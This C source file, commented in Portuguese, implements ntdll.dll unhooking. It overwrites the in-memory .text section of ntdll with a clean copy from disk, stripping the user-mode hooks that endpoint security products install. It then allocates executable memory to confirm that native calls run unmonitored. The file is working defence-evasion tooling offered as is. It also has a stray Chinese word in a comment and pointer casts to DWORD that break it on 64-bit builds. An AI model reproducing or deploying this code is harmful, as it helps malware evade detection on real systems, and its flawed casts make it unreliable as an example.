#include <windows.h>
#include <stdio.h>

// Função para aplicar o unhooking da ntdll.dll
BOOL UnhookNtdll() {
    // 1. Obter o endereço base da ntdll.dll já carregada no processo
    HMODULE hLocalNtdll = GetModuleHandleA("ntdll.dll");
    if (!hLocalNtdll) return FALSE;

    // 2. Abrir o arquivo original da ntdll.dll direto do disco
    // Nota: Em WOW64 (processo 32-bit em SO 64-bit), o Windows redireciona
    // automaticamente o System32 para SysWOW64, pegando a ntdll 32-bit correta.
    HANDLE hFile = CreateFileA("C:\\Windows\\System32\\ntdll.dll", GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    // 3. Criar um mapeamento do arquivo em memória para leitura
    HANDLE hMapping = CreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    if (!hMapping) {
        CloseHandle(hFile);
        return FALSE;
    }

    // 4. Obter o ponteiro da ntdll limpa mapeada do disco
    LPVOID pMappingNtdll = MapViewOfFile(hMapping, FILE_MAP_READ, 0, 0, 0);
    if (!pMappingNtdll) {
        CloseHandle(hMapping);
        CloseHandle(hFile);
        return FALSE;
    }

    // 解析 (Parsear) as estruturas PE para encontrar a seção .text
    PIMAGE_DOS_HEADER localDosHeader = (PIMAGE_DOS_HEADER)hLocalNtdll;
    PIMAGE_NT_HEADERS localNtHeaders = (PIMAGE_NT_HEADERS)((DWORD)hLocalNtdll + localDosHeader->e_lfanew);

    // Percorrer as seções da ntdll para achar a .text
    for (WORD i = 0; i < localNtHeaders->FileHeader.NumberOfSections; i++) {
        PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((DWORD)IMAGE_FIRST_SECTION(localNtHeaders) + ((DWORD)i * sizeof(IMAGE_SECTION_HEADER)));
        
        // Verificar se a seção atual é a .text (onde ficam as funções nativas)
        if (strcmp((char*)sectionHeader->Name, ".text") == 0) {
            LPVOID pLocalPosition = (LPVOID)((DWORD)hLocalNtdll + sectionHeader->VirtualAddress);
            LPVOID pMappingPosition = (LPVOID)((DWORD)pMappingNtdll + sectionHeader->VirtualAddress);
            SIZE_T sectionSize = sectionHeader->Misc.VirtualSize;

            DWORD oldProtect;
            // Alterar a permissão da ntdll local para gravação
            if (VirtualProtect(pLocalPosition, sectionSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                
                printf("[*] Substituindo secao .text modificada por bytes originais do disco...\n");
                // Copiar os bytes limpos por cima dos ganchos (hooks)
                CopyMemory(pLocalPosition, pMappingPosition, sectionSize);
                
                // Restaurar as permissões de memória originais
                VirtualProtect(pLocalPosition, sectionSize, oldProtect, &oldProtect);
                
                // Limpar handles e visões de arquivo criadas
                UnmapViewOfFile(pMappingNtdll);
                CloseHandle(hMapping);
                CloseHandle(hFile);
                return TRUE;
            }
        }
    }

    UnmapViewOfFile(pMappingNtdll);
    CloseHandle(hMapping);
    CloseHandle(hFile);
    return FALSE;
}

// Protótipo para o teste de alocação pós-unhooking
typedef LONG NTSTATUS;
typedef NTSTATUS(NTAPI* ZwAllocateVirtualMemory_t)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

int main() {
    printf("[*] Iniciando processo de Unhooking da ntdll.dll...\n");
    
    if (UnhookNtdll()) {
        printf("[+] Unhooking executado com sucesso! A ntdll em memoria esta limpa.\n");
    } else {
        printf("[-] Falha ao executar o unhooking.\n");
        return 1;
    }

    // Testando se a ntdll continua funcionando normalmente após a restauração
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    ZwAllocateVirtualMemory_t ZwAllocateVirtualMemory = (ZwAllocateVirtualMemory_t)GetProcAddress(hNtdll, "ZwAllocateVirtualMemory");

    if (ZwAllocateVirtualMemory) {
        PVOID baseAddress = NULL;
        SIZE_T regionSize = 4096;

        NTSTATUS status = ZwAllocateVirtualMemory((HANDLE)-1, &baseAddress, 0, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (status == 0x00000000) {
            printf("[+] Sucesso! Chamada nativa executada em ntdll sem ganchos: 0x%p\n", baseAddress);
            VirtualFree(baseAddress, 0, MEM_RELEASE);
        } else {
            printf("[-] Falha na alocacao pós-unhooking. NTSTATUS: 0x%lX\n", status);
        }
    }

    return 0;
}